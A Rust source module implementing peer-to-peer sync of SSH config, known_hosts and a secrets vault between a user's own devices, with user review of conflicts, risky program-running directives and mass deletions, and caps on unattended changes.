//! A sync between two of the user's devices, once each made sure the other
//! is one (see [`conversation`]).
//!
//! 1. Each sends its [`Manifest`]: hosts, their server keys, and the
//!    records of the user's devices, projects and contacts. The side that
//!    connected goes first. When both sync the vault's entries
//!    ([`Entries`]), each then sends its copy of the vault
//!    ([`SyncStore::vault_copy`]) as bytes.
//! 2. Each works out on its own what to take ([`plan`], [`SyncStore::vault_plan`])
//!    and sorts it:
//!    - changes nobody needs to look at;
//!    - changes that add a directive running a program or reaching beyond
//!      the host, or a variable that makes programs load code;
//!    - deletions past [`MASS_DELETE`] in a day from the user's other
//!      devices, all of them together, hosts and the vault's items counted
//!      alike, those made without asking before included;
//!    - conflicts.
//! 3. The user of the side that connected decides on all but the first
//!    kind; its choices on conflicts go to the other side
//!    ([`Message::Decisions`]). The other side puts off its own risky
//!    changes and mass deletions: its user is asked when they sync from it.
//!    A risky change the user chose, a conflict settled for the other
//!    computer's version included, is made only once they allow it in a
//!    system dialog ([`User::allow_risky`], [`User::allow_risky_variables`]),
//!    which a script in the page can't answer; what they don't allow waits
//!    for the next sync.
//! 4. Each writes its files and its vault (after a backup) and says what it
//!    has now ([`Message::Applied`]). What both have alike becomes the
//!    snapshot for next time ([`agree`], [`agree_hashed`]).
//!
//! [`conversation`]: super::conversation
//! [`SyncStore::vault_copy`]: super::SyncStore::vault_copy
//! [`SyncStore::vault_plan`]: super::SyncStore::vault_plan
//! [`User::allow_risky`]: super::User::allow_risky
//! [`User::allow_risky_variables`]: super::User::allow_risky_variables

use std::collections::{BTreeMap, BTreeSet};
use std::time::Instant;

use serde::{Deserialize, Serialize};
use time::OffsetDateTime;
use time::format_description::well_known::Rfc3339;
use zeroize::Zeroizing;

use super::losses;
use super::transfer::STEP_TIMEOUT;
use super::{
    ANSWER_TIMEOUT, Entries, IO_TIMEOUT, POLL, PairingFailure, PairingPhase, Side, VaultItems,
    broken,
};
use crate::config::SshConfig;
use crate::known_hosts::KnownHosts;
use crate::p2p::connection::Connection;
use crate::p2p::protocol::{AUTO_SYNC, EntrySync, OWN_KEY, VAULT_KEY, VaultDecisions};
use crate::p2p::{Message, PeerKey, Session};
use crate::sync::history::{self, Settled, SettledConflict, SyncRecord};
use crate::sync::host_keys::{self, KeysDiffer, ServerKey};
use crate::sync::hosts::{self, RiskyLine};
use crate::sync::{
    Base, Change, Conflict, Hasher, MAX_MANIFEST, Manifest, agree, agree_hashed, digest, digests,
    plan, vault_digest,
};
use crate::vault::envs::files::CloudService;
use crate::vault::projects::ProjectRecord;
use crate::vault::sync::{
    Counts, Party, VaultBase, VaultChange, VaultChoices, VaultConflict, VaultCounts, VaultPlan,
    record_times,
};
use crate::vault::{ContactRecord, DeviceRecord, MAX_DATABASE_SIZE, RecoveryTold, learned_devices};

/// More deletions than this within [`DELETION_WINDOW`] from the user's
/// other devices, all of them together, need the user's yes: a device
/// can't get more by syncing under other names or through another one.
pub const MASS_DELETE: usize = 5;
/// Over how long deletions from the user's other devices are counted, in
/// seconds; and what syncs write without this device's user.
const DELETION_WINDOW: i64 = 24 * 60 * 60;
/// More items than this written within [`DELETION_WINDOW`] by syncs this
/// device's user didn't start (those it answers, and automatic ones), from
/// all the user's devices together, hosts, server keys and the vault's
/// items added or changed: a sync that would pass it writes none of its
/// changes, which wait for a sync the user starts here. So a device can't
/// push edit after edit until the history's oldest records are gone.
pub const UNATTENDED_CHANGES: usize = 100;

/// What a sync starts from on one side.
pub struct SyncLocal {
    pub config: SshConfig,
    pub known: KnownHosts,
    pub devices: Vec<DeviceRecord>,
    pub projects: Vec<ProjectRecord>,
    pub contacts: Vec<ContactRecord>,
    pub state: SyncState,
    pub hasher: Hasher,
}

/// What one computer keeps about its last sync with another device.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SyncState {
    pub base: Base,
    /// Risky changes this user said no to, by host: the digest of the
    /// version turned down, which is then not asked about again.
    #[serde(default)]
    pub declined: BTreeMap<String, String>,
    /// When the last sync ended: RFC 3339, UTC.
    #[serde(default)]
    pub synced: Option<String>,
    /// The vault's snapshot of the last sync, and the groups paired.
    #[serde(default)]
    pub vault: VaultBase,
    /// The vault's risky changes this user said no to, by item: the
    /// version turned down.
    #[serde(default)]
    pub vault_declined: BTreeMap<String, String>,
    /// Deletions this computer made from the user's other devices without
    /// asking, whichever they came from: when (seconds since 1970) and how
    /// many. Those of the last [`DELETION_WINDOW`] count with a sync's own.
    /// Kept apart from each device's state, one list for this device
    /// ([`super::SyncStore::sync_unasked`]), written before a sync changes
    /// anything; the conversation reads it from
    /// [`super::SyncStore::unasked`], never from a kept state.
    #[serde(skip)]
    pub unasked: Vec<(i64, u32)>,
    /// What syncs this device's user didn't start wrote here, whichever
    /// device they were with: when (seconds since 1970) and how many items.
    /// Those of the last [`DELETION_WINDOW`] count towards
    /// [`UNATTENDED_CHANGES`]. Kept apart as [`Self::unasked`] is
    /// ([`super::SyncStore::sync_unattended`],
    /// [`super::SyncStore::unattended`]).
    #[serde(skip)]
    pub unattended: Vec<(i64, u32)>,
    /// What waits after the last sync with that device, for a user to look
    /// at; `None` when nothing does.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub waits: Option<Waits>,
    /// Whether that device's `Hello` at the last sync with it, whoever
    /// started it, said it knows automatic syncs ([`AUTO_SYNC`]): only
    /// then (`Some(true)`) is one started with it, so an older version never
    /// sees one. `None` until the first sync since this version: then
    /// nothing is known of it yet, and they sync only by hand until one;
    /// `Some(false)` once a sync showed it doesn't know them (an older
    /// version).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub knows_auto: Option<bool>,
    /// The key own devices share that device was on after the last sync
    /// with it; `None` until the first one since this version.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub own_key: Option<OnKey>,
    /// The recovery key that device's vault was under at the last sync with
    /// it, as it told, or as a sync showed for a version that doesn't tell;
    /// `None` until then.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub recovery: Option<RecoveryTold>,
    /// What the last sync left that device with; `None` until the first one
    /// since this version.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub there: Option<There>,
}

/// What a sync left the other device with, where the snapshots alone don't
/// tell: for what only this device has ([`super::start_over`]).
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct There {
    /// When the vaults last synced: RFC 3339, UTC.
    pub vault: Option<String>,
    /// The items the two still had apart then, though the snapshot keeps
    /// them as they once agreed ([`agree_hashed`]): a change or a deletion
    /// one side's user put off or turned down. Whether that device has
    /// another version (`true`) or none.
    #[serde(default)]
    pub apart: BTreeMap<String, bool>,
    /// The projects and contacts both had, by when each last changed
    /// ([`crate::vault::sync::record_times`]). `None` while that device's
    /// version doesn't say that it wrote them.
    #[serde(default)]
    pub records: Option<BTreeMap<String, i64>>,
}

/// The key own devices share that another of them is on, as this device
/// last heard.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct OnKey {
    /// The name of one this device keeps
    /// ([`crate::p2p::own::OwnKey::name`]): it can be met under it.
    pub name: String,
    /// Its version takes a new one ([`crate::p2p::protocol::OWN_KEY`]).
    pub renews: bool,
    /// The name of the one it was told of here and stays without, though it
    /// knows of every loss behind it: its vault is in a cloud folder.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub keeps: Option<String>,
}

impl OnKey {
    /// The key named `name`, which the device got as it is.
    pub fn new(name: String) -> Self {
        Self {
            name,
            renews: true,
            keeps: None,
        }
    }
}

/// What a sync left waiting, for the user of either device: it comes up in
/// the next sync this device's user starts with that device (its review
/// holds exactly those items: they still differ from the snapshot), or in
/// one the other's user starts there.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Waits {
    /// Conflicts left for a later sync.
    pub conflicts: u32,
    /// Changes put off for this device's user.
    pub here: u32,
    /// Changes put off for the other device's user, as it said.
    pub there: u32,
    /// Since the first sync in a row that left something waiting: RFC
    /// 3339, UTC.
    pub since: String,
}

impl Waits {
    /// What waits after a sync that ended with `summary` at `now`; `before`
    /// is what waited after the one before, whose time stays.
    fn after(summary: &SyncSummary, before: Option<&Self>, now: &str) -> Option<Self> {
        let waits = Self {
            conflicts: summary.conflicts,
            here: summary.deferred,
            there: summary.deferred_there,
            since: before.map_or_else(|| now.to_owned(), |before| before.since.clone()),
        };
        (waits.conflicts > 0 || waits.here > 0 || waits.there > 0).then_some(waits)
    }
}

/// How many in `counts` were made in the [`DELETION_WINDOW`] before `now`;
/// one dated after `now` (a clock set back) counts too.
fn recent(counts: &[(i64, u32)], now: i64) -> usize {
    counts
        .iter()
        .filter(|(when, _)| now - when < DELETION_WINDOW)
        .map(|(_, count)| usize::try_from(*count).unwrap_or(usize::MAX))
        .fold(0, usize::saturating_add)
}

/// Remembers `made` in `counts` as of now, and forgets those older than
/// [`DELETION_WINDOW`]; whether there were any.
fn note(counts: &mut Vec<(i64, u32)>, now: i64, made: usize) -> bool {
    counts.retain(|(when, _)| now - when < DELETION_WINDOW);
    if made > 0 {
        counts.push((now, count(made)));
    }
    made > 0
}

impl SyncState {
    /// Deletions made from the device without asking in the
    /// [`DELETION_WINDOW`] before `now`.
    fn recent_unasked(&self, now: i64) -> usize {
        recent(&self.unasked, now)
    }

    /// Remembers `made` deletions made now without asking; whether there
    /// were any.
    fn note_unasked(&mut self, now: i64, made: usize) -> bool {
        note(&mut self.unasked, now, made)
    }

    /// What [`Self::unasked`] is when it can't be read: at the limit for a
    /// day, so that deletions wait for the user rather than go unasked.
    pub fn at_the_limit(now: i64) -> Vec<(i64, u32)> {
        vec![(now, count(MASS_DELETE))]
    }

    /// What [`Self::unattended`] is when it can't be read: at the limit for
    /// a day, so that changes wait for the user rather than go unseen.
    pub fn unattended_at_the_limit(now: i64) -> Vec<(i64, u32)> {
        vec![(now, count(UNATTENDED_CHANGES))]
    }
}

/// What a sync writes: the files that changed, checked against the
/// revisions they had when it started, and the other side's device,
/// project and contact records.
pub struct SyncWrite {
    pub config: Option<SshConfig>,
    pub config_revision: String,
    pub known: Option<KnownHosts>,
    pub known_revision: String,
    pub devices: Vec<DeviceRecord>,
    pub projects: Vec<ProjectRecord>,
    pub contacts: Vec<ContactRecord>,
    /// The config loses hosts: a kept backup goes first.
    pub deletes: bool,
    /// An automatic sync's: the files' backups go in the rotation of
    /// automatic syncs' ([`crate::fsutil::auto_backup`]).
    pub auto: bool,
}

/// How far a sync's write got: each file once it is as the sync wrote it,
/// so the sync history says what changed even when a later step failed.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Wrote {
    /// `~/.ssh/config`.
    pub config: bool,
    /// `known_hosts`.
    pub known: bool,
}

/// What the other side's `Hello` said it knows, for a sync.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Knows {
    /// Automatic syncs ([`SyncState::knows_auto`]).
    pub auto: bool,
    /// Telling losses and renewing the key own devices share
    /// ([`super::losses`]).
    pub own_key: bool,
    /// Telling of the recovery key, and copies of the vault encrypted for
    /// the session ([`super::recovery`]).
    pub recovery: bool,
}

impl Knows {
    /// What the `features` of a `Hello` name.
    pub(super) fn of(features: &[String]) -> Self {
        let names = |feature: &str| features.iter().any(|named| named == feature);
        Self {
            auto: names(AUTO_SYNC),
            own_key: names(OWN_KEY),
            recovery: names(OWN_KEY) && names(VAULT_KEY),
        }
    }
}

/// What the user of the side that connected decides on.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS), ts(export, export_to = crate::TS_DIR))]
pub struct Review {
    /// Hosts both computers changed, differently.
    pub conflicts: Vec<Conflict>,
    /// Changes that add a directive running a program or reaching beyond
    /// the host.
    pub risky: Vec<RiskyChange>,
    /// Hosts the other computer deleted, when the deletions from it pass
    /// [`MASS_DELETE`] in a day.
    pub deletions: Vec<String>,
    /// The same for the vault's entries and groups.
    pub vault: VaultReview,
}

/// What the user decides on of the vault's entries and groups.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS), ts(export, export_to = crate::TS_DIR))]
pub struct VaultReview {
    /// Items both computers changed, differently, or one deleted and the
    /// other changed.
    pub conflicts: Vec<VaultConflict>,
    /// Changes that add or change a variable that makes programs load code.
    pub risky: Vec<VaultChange>,
    /// What leaves the vault or goes to the recycle bin, when the deletions
    /// from the other computer pass [`MASS_DELETE`] in a day.
    pub deletions: Vec<VaultChange>,
}

impl Review {
    /// Whether the user may see `field` of `item` while this review is
    /// open: a text field that differs in a conflict both computers
    /// changed, never a 2FA secret.
    pub fn may_show(&self, item: &str, field: &str) -> bool {
        field
            .strip_prefix("s:")
            .is_some_and(|name| !crate::vault::is_otp_field(name))
            && self.vault.conflicts.iter().any(|conflict| {
                conflict.id == item
                    && conflict.here == Party::Changed
                    && conflict.there == Party::Changed
                    && conflict.fields.iter().any(|f| f == field)
            })
    }

    fn is_empty(&self) -> bool {
        self.conflicts.is_empty()
            && self.risky.is_empty()
            && self.deletions.is_empty()
            && self.vault.conflicts.is_empty()
            && self.vault.risky.is_empty()
            && self.vault.deletions.is_empty()
    }
}

/// A risky change: the host and the directives it would add.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS), ts(export, export_to = crate::TS_DIR))]
pub struct RiskyChange {
    pub id: String,
    pub lines: Vec<RiskyLine>,
}

/// An environment's variables a sync adds or changes that make programs
/// load code, as the system dialog lists them.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RiskyVariables {
    /// The environment's entry id.
    pub id: String,
    /// The environment, for people: `Shop · backend · prod`.
    pub environment: String,
    pub names: Vec<String>,
}

/// The user's choices on a [`Review`]; what is in no list waits for the
/// next sync.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "camelCase")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS), ts(export, export_to = crate::TS_DIR))]
pub struct SyncDecisions {
    /// Conflicts where this computer's version stays.
    #[serde(default)]
    pub mine: Vec<String>,
    /// Conflicts where the other computer's version stays.
    #[serde(default)]
    pub theirs: Vec<String>,
    /// Risky changes to make.
    #[serde(default)]
    pub apply: Vec<String>,
    /// Risky changes turned down: not asked about again.
    #[serde(default)]
    pub decline: Vec<String>,
    /// Make the deletions, hosts' and the vault's.
    #[serde(default)]
    pub delete: bool,
    /// The same as `mine`, `theirs`, `apply` and `decline` for the vault's
    /// entries and groups, by id.
    #[serde(default)]
    pub vault_mine: Vec<String>,
    #[serde(default)]
    pub vault_theirs: Vec<String>,
    #[serde(default)]
    pub vault_apply: Vec<String>,
    #[serde(default)]
    pub vault_decline: Vec<String>,
}

/// What one side of a sync changed on its side, as it tells the other in
/// [`Message::Applied`]: both then say what happened on both.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default, rename_all = "camelCase")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS), ts(export, export_to = crate::TS_DIR))]
pub struct Took {
    /// Hosts added, changed and deleted.
    pub hosts: Counts,
    /// Server keys added to `known_hosts`.
    pub keys_added: u32,
    /// What the vault took, by kind.
    pub vault: VaultCounts,
}

impl Took {
    fn of(summary: &SyncSummary) -> Self {
        Self {
            hosts: Counts {
                added: summary.added,
                changed: summary.changed,
                removed: summary.removed,
            },
            keys_added: summary.keys_added,
            vault: summary.vault,
        }
    }
}

/// How a sync went on this side.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS), ts(export, export_to = crate::TS_DIR))]
pub struct SyncSummary {
    /// Hosts added, changed and deleted here.
    pub added: u32,
    pub changed: u32,
    pub removed: u32,
    /// Server keys added to `known_hosts` here.
    pub keys_added: u32,
    /// Devices the other computer's records made the user's here: their
    /// names. Shown, so a device learned through a sync is never silent.
    pub devices_added: Vec<String>,
    /// Hosts the two trust different keys for: shown, never resolved.
    pub keys_differ: Vec<KeysDiffer>,
    /// Changes put off for this computer's user, and for the other's.
    pub deferred: u32,
    pub deferred_there: u32,
    /// Conflicts left for a later sync.
    pub conflicts: u32,
    /// Changes `ssh_config` didn't take.
    pub failed: u32,
    /// What the vault took, by kind.
    pub vault: VaultCounts,
    /// Why the vault's entries didn't sync, when they didn't.
    pub vault_off: Option<VaultOff>,
    /// What the other side changed on its side, as it said; `None` when it
    /// didn't (a version before it, or its writes failed): not known.
    pub there: Option<Took>,
    /// The sync history's record of this sync, when this side keeps one
    /// and the sync changed something here that Undo can put back.
    pub record: Option<String>,
}

/// Why the vault's entries didn't sync.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(tag = "type", rename_all = "camelCase")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS), ts(export, export_to = crate::TS_DIR))]
pub enum VaultOff {
    /// A vault is in a folder this cloud service keeps in step: this
    /// computer's (`here`) or the other's.
    Cloud { service: CloudService, here: bool },
    /// The other device's version doesn't sync them.
    Version,
}

impl VaultOff {
    /// Why entries don't sync, from what both sides said; `None` when they
    /// do, or this side doesn't either (its vault is locked).
    fn of(entries: Entries) -> Option<Self> {
        if EntrySync::agreed(entries.mine, entries.theirs).is_some() {
            return None;
        }
        match (entries.mine, entries.theirs) {
            (Some(EntrySync::Cloud { service }), _) => Some(Self::Cloud {
                service,
                here: true,
            }),
            (_, Some(EntrySync::Cloud { service })) => Some(Self::Cloud {
                service,
                here: false,
            }),
            (Some(EntrySync::On { .. }), _) => Some(Self::Version),
            _ => None,
        }
    }
}

/// The rest of the conversation on either side: `auto` for an automatic
/// sync, which asks nobody anything; `knows`, what the other side's `Hello`
/// said it does.
pub fn run(
    session: &mut Session<impl Connection>,
    side: &impl Side,
    peer: PeerKey,
    entries: Entries,
    (auto, knows): (bool, Knows),
) -> PairingPhase {
    talk(session, side, peer, entries, (auto, knows))
        .unwrap_or_else(|reason| PairingPhase::Failed { reason })
}

/// What a plan holds, sorted by who has to look at it.
#[derive(Default)]
struct Sorted {
    safe: Vec<Change>,
    risky: Vec<(Change, Vec<RiskyLine>)>,
    deletions: Vec<Change>,
    conflicts: Vec<Conflict>,
    vault: VaultSorted,
    /// Deletions that go without asking: few enough today.
    unasked: usize,
}

/// The vault's part of [`Sorted`].
#[derive(Default)]
struct VaultSorted {
    safe: Vec<VaultChange>,
    risky: Vec<VaultChange>,
    removals: Vec<VaultChange>,
    conflicts: Vec<VaultConflict>,
}

/// The vault's part of a sync.
enum VaultPart {
    /// Its entries don't sync.
    Off,
    /// Both vaults hold the same items ([`Manifest::vault`]): no copy
    /// crossed. This side's items as they are.
    Alike(VaultItems),
    /// What to take from the other side's copy.
    Plan(VaultPlan),
}

impl VaultPart {
    fn plan(&self) -> Option<&VaultPlan> {
        match self {
            Self::Plan(plan) => Some(plan),
            _ => None,
        }
    }
}

/// What a sync goes by, once both sides said what they have.
struct Begun {
    /// The key the peer can be met under next.
    on_key: OnKey,
    local: SyncLocal,
    vault: VaultPart,
    mine: Manifest,
    theirs: Manifest,
}

/// Tells of losses, hands on the shared key, and swaps what both have.
fn begin(
    session: &mut Session<impl Connection>,
    side: &impl Side,
    peer: PeerKey,
    (entries, knows): (Entries, Knows),
    shared: &Hasher,
) -> Result<Begun, PairingFailure> {
    // Losses and the shared key come first: with one of the user's devices
    // that may be lost, nothing else is said.
    let (on_key, recovery) = losses::settle(session, side, peer, knows)?;
    let mut local = side.sync_load(peer)?;
    local.state.unasked = unasked(side);
    local.state.unattended = unattended(side);
    // The vault's items now, when its entries sync: their digest goes in
    // the manifest, and when both are alike no copy crosses.
    let items = match EntrySync::agreed(entries.mine, entries.theirs) {
        Some(_) => {
            if !knows.recovery && !same_recovery(side, &local.state)? {
                return Err(PairingFailure::OldRecoveryKey);
            }
            Some(side.vault_items(&local.state.vault.pairs, shared)?)
        }
        None => None,
    };
    let (mine, theirs) = swap_manifests(session, &local, items.as_ref())?;
    if !knows.own_key {
        losses::heard_in(side, peer, &theirs.devices)?;
    }
    let vault = match items {
        Some(items) if alike(&mine, &theirs) => VaultPart::Alike(items),
        Some(_) => VaultPart::Plan(swap_vault(session, side, &local.state.vault, knows)?),
        None => VaultPart::Off,
    };
    local.state.recovery = match &vault {
        _ if knows.recovery => recovery,
        // Its copy opened with this vault's recovery key.
        VaultPart::Plan(_) => side.losses()?.recovery,
        _ => local.state.recovery,
    };
    Ok(Begun {
        on_key,
        local,
        vault,
        mine,
        theirs,
    })
}

/// Whether a device whose version doesn't tell of its recovery key is under
/// this one's, for all this side knows from `state`.
fn same_recovery(side: &impl Side, state: &SyncState) -> Result<bool, PairingFailure> {
    let Some(theirs) = &state.recovery else {
        return Ok(true);
    };
    Ok(side
        .losses()?
        .recovery
        .is_none_or(|mine| mine.id == theirs.id))
}

fn talk(
    session: &mut Session<impl Connection>,
    side: &impl Side,
    peer: PeerKey,
    entries: Entries,
    (auto, knows): (bool, Knows),
) -> Result<PairingPhase, PairingFailure> {
    let initiator = session.is_initiator();
    // The key of the session: both sides have it, whichever is current.
    let shared = session.own_key().ok_or(PairingFailure::NotOwn)?;
    let shared = Hasher::new(shared.digest_key());
    side.show(None, &PairingPhase::Syncing { percent: None });
    let Begun {
        on_key,
        local,
        vault,
        mine,
        theirs,
    } = begin(session, side, peer, (entries, knows), &shared)?;
    let sorted = sort(
        &local,
        &plan(&local.state.base, &local.hasher, &mine.hosts, &theirs.hosts),
        vault.plan(),
    );
    let decisions = settle(
        session,
        side,
        &local.config,
        &sorted,
        (vault.plan().is_some(), auto),
    )?;
    let mut summary = SyncSummary {
        vault_off: VaultOff::of(entries),
        ..SyncSummary::default()
    };
    let mut state = local.state.clone();
    state.knows_auto = Some(knows.auto);
    state.own_key = Some(on_key);
    // On the side that didn't connect, what the other user's choices on
    // conflicts delete counts with the sync's other deletions too.
    let now = OffsetDateTime::now_utc().unix_timestamp();
    let decided = if initiator {
        0
    } else {
        decided_deletions(&sorted, &decisions)
    };
    let within = local.state.recent_unasked(now) + sorted.unasked + decided <= MASS_DELETE;
    let mut unasked = sorted.unasked + if within { decided } else { 0 };
    let choice = Choice {
        initiator,
        within,
        decisions: &decisions,
    };
    let mut settled = Vec::new();
    let mut vault_choices = choose_vault(
        &choice,
        &sorted.vault,
        &mut state,
        &mut summary,
        &mut settled,
    );
    let mut changes = choose(
        &choice,
        &local.config,
        sorted,
        &mut state,
        &mut summary,
        &mut settled,
    );
    let undone_keys = side.undone_keys(&local.known);
    let mut hosts = apply_hosts(&local, &changes, &theirs, &undone_keys, &mut summary);
    let mut held = false;

    // What this sync writes here without this device's user: its own
    // syncs by hand don't count.
    if !initiator || auto {
        let written = written(&summary, vault.plan(), &vault_choices);
        if recent(&local.state.unattended, now) + written > UNATTENDED_CHANGES {
            hold(&mut summary, &mut changes, &mut vault_choices, &mut settled);
            hosts = (local.config.clone(), local.known.clone(), Vec::new());
            unasked = 0;
            held = true;
        } else if note(&mut state.unattended, now, written) {
            // Kept before anything changes, as the deletions are.
            side.sync_unattended(&state.unattended)?;
        }
    }
    if state.note_unasked(now, unasked) {
        // Kept before anything changes: a sync that ends early counts too.
        side.sync_unasked(&state.unasked)?;
    }
    // Marked lost, or removed, while the two talked: nothing of it is
    // written.
    if !side.is_own(peer) {
        return Err(PairingFailure::NotOwn);
    }
    write(
        session,
        side,
        peer,
        Chosen {
            initiator,
            auto,
            held,
            local,
            theirs,
            hosts,
            vault,
            vault_choices,
            changes,
            state,
            summary,
            settled,
            shared,
        },
    )
}

/// Whether both manifests say the two vaults hold the same items: never
/// when either has no digest (a version before it).
fn alike(mine: &Manifest, theirs: &Manifest) -> bool {
    mine.vault.is_some() && mine.vault == theirs.vault
}

/// How many items `summary` and `choices` write here, added or changed:
/// hosts, server keys and the vault's items; deletions count apart
/// ([`MASS_DELETE`]).
fn written(summary: &SyncSummary, plan: Option<&VaultPlan>, choices: &VaultChoices) -> usize {
    let hosts = [summary.added, summary.changed, summary.keys_added]
        .into_iter()
        .map(|n| usize::try_from(n).unwrap_or(usize::MAX))
        .fold(0, usize::saturating_add);
    let vault = plan.map_or(0, |plan| {
        let changes = plan
            .changes
            .iter()
            .filter(|c| !c.removal && choices.make.contains(&c.id))
            .count();
        let conflicts = plan
            .conflicts
            .iter()
            .filter(|c| !removes(c) && choices.theirs.contains(&c.id))
            .count();
        changes + conflicts
    });
    hosts.saturating_add(vault)
}

/// Holds all of a sync's changes past [`UNATTENDED_CHANGES`]: none is
/// written, so the vault isn't saved at all; each waits for a sync this
/// device's user starts, its snapshot left as it was. A conflict settled
/// for this side's version waits for nothing: the other side takes it, and
/// only the other's version doesn't go among the entry's earlier ones here.
fn hold(
    summary: &mut SyncSummary,
    changes: &mut Vec<Change>,
    vault: &mut VaultChoices,
    settled: &mut [SettledConflict],
) {
    let held = [
        changes.len(),
        usize::try_from(summary.keys_added).unwrap_or(usize::MAX),
        vault.make.len(),
        vault.theirs.len(),
    ]
    .into_iter()
    .fold(0, usize::saturating_add);
    summary.deferred = summary.deferred.saturating_add(count(held));
    (summary.added, summary.changed, summary.removed) = (0, 0, 0);
    (summary.keys_added, summary.failed) = (0, 0);
    changes.clear();
    vault.make.clear();
    vault.theirs.clear();
    vault.kept.clear();
    for conflict in settled {
        if conflict.settled == Settled::Theirs {
            conflict.settled = Settled::Waits;
        }
    }
}

/// What a sync chose to change here, for [`write`].
struct Chosen {
    initiator: bool,
    auto: bool,
    /// Past [`UNATTENDED_CHANGES`]: the vault isn't written ([`hold`]).
    held: bool,
    local: SyncLocal,
    theirs: Manifest,
    /// The config and `known_hosts` after the sync, and the server keys it
    /// adds ([`apply_hosts`]).
    hosts: (SshConfig, KnownHosts, Vec<ServerKey>),
    vault: VaultPart,
    vault_choices: VaultChoices,
    changes: Vec<Change>,
    state: SyncState,
    summary: SyncSummary,
    settled: Vec<SettledConflict>,
    /// What both sides hash the vault's items with for each other.
    shared: Hasher,
}

/// Writes what a sync chose, keeps its record in the sync history, and
/// agrees with the other side on what each now has.
fn write(
    session: &mut Session<impl Connection>,
    side: &impl Side,
    peer: PeerKey,
    chosen: Chosen,
) -> Result<PairingPhase, PairingFailure> {
    let Chosen {
        initiator,
        auto,
        held,
        local,
        theirs,
        hosts: (config, known, keys_added),
        vault,
        vault_choices,
        changes,
        mut state,
        mut summary,
        settled,
        shared,
    } = chosen;
    let learned = learned_devices(&local.devices, &theirs.devices);
    let mut on_disk = Wrote::default();
    let written = side.sync_write(
        peer,
        &SyncWrite {
            config: (config != local.config).then(|| config.clone()),
            config_revision: local.config.revision(),
            known: (known != local.known).then_some(known),
            known_revision: local.known.revision(),
            devices: theirs.devices.clone(),
            projects: theirs.projects.clone(),
            contacts: theirs.contacts.clone(),
            deletes: changes.iter().any(|c| matches!(c, Change::Delete(_))),
            auto,
        },
        &mut on_disk,
    );
    let vault_written = vault.plan().filter(|_| !held).map(|plan| {
        side.vault_apply(plan, &vault_choices, auto).map(|applied| {
            summary.vault = applied.counts;
            applied.history
        })
    });
    // The record, kept before the last message: a sync that breaks off
    // after writing has one too.
    let mut record = SyncRecord::new(
        peer.to_string(),
        side.knows(peer).ok().flatten().unwrap_or_default(),
        initiator,
    );
    record.auto = auto;
    // What reached the disk, even if a later step failed.
    record.took_files(on_disk, (&local.config, &config), keys_added);
    if written.is_ok() {
        record.counts.devices_added = learned.iter().map(|device| device.name.clone()).collect();
    }
    let copy = vault_written
        .as_ref()
        .and_then(|written| written.as_ref().ok())
        .and_then(|applied| record.took_vault(applied));
    record.count(&summary, on_disk, settled);
    let mut kept =
        record.worth_keeping() && side.keep_record(&record, copy.as_deref().map(Vec::as_slice));
    drop(copy);
    let vault_now = match vault.plan() {
        Some(plan) => Some(side.vault_items(&plan.pairs, &shared)?),
        None => None,
    };
    // What is on disk now: the other side's snapshot must match it.
    let after = hosts::portable(if on_disk.config {
        &config
    } else {
        &local.config
    });
    // What changed here goes along for the other side to show: only what
    // was written, so nothing when writing failed.
    let wrote = written.is_ok() && !matches!(vault_written, Some(Err(_)));
    let there = swap_applied(
        session,
        Applied {
            hashes: digests(&after),
            deferred: summary.deferred,
            vault: vault_now
                .as_ref()
                .map(|now| now.digests.clone())
                .unwrap_or_default(),
            took: wrote.then(|| Took::of(&summary)),
        },
    )?;
    record.counts.deferred_there = there.deferred;
    record.counts.there = there.took;
    if kept || record.worth_keeping() {
        // What the other side said it changed; the copy is kept already.
        kept |= side.keep_record(&record, None);
    }
    written?;
    summary.devices_added = learned.into_iter().map(|device| device.name).collect();
    vault_written.transpose()?;
    summary.deferred_there = there.deferred;
    summary.there = there.took;
    summary.record = (kept && record.undoable()).then(|| record.id.clone());

    state.base = agree(&local.state.base, &local.hasher, &after, &there.hashes);
    let now = (&vault, vault_now.as_ref());
    agree_vault(&mut state, &local, &theirs, now, &there);
    dated(&mut state, &theirs, &summary, local.state.waits.as_ref());
    side.sync_keep(peer, &state)?;
    Ok(PairingPhase::Synced { summary })
}

/// Dates the snapshot `state` and keeps what waits after `summary` (since
/// `before` if something waited already). A host turned down is
/// remembered only while the other side still offers it as it was.
fn dated(state: &mut SyncState, theirs: &Manifest, summary: &SyncSummary, before: Option<&Waits>) {
    let offered = digests(&theirs.hosts);
    state
        .declined
        .retain(|id, declined| offered.get(id) == Some(declined));
    state.synced = OffsetDateTime::now_utc().format(&Rfc3339).ok();
    state.waits = Waits::after(summary, before, state.synced.as_deref().unwrap_or_default());
}

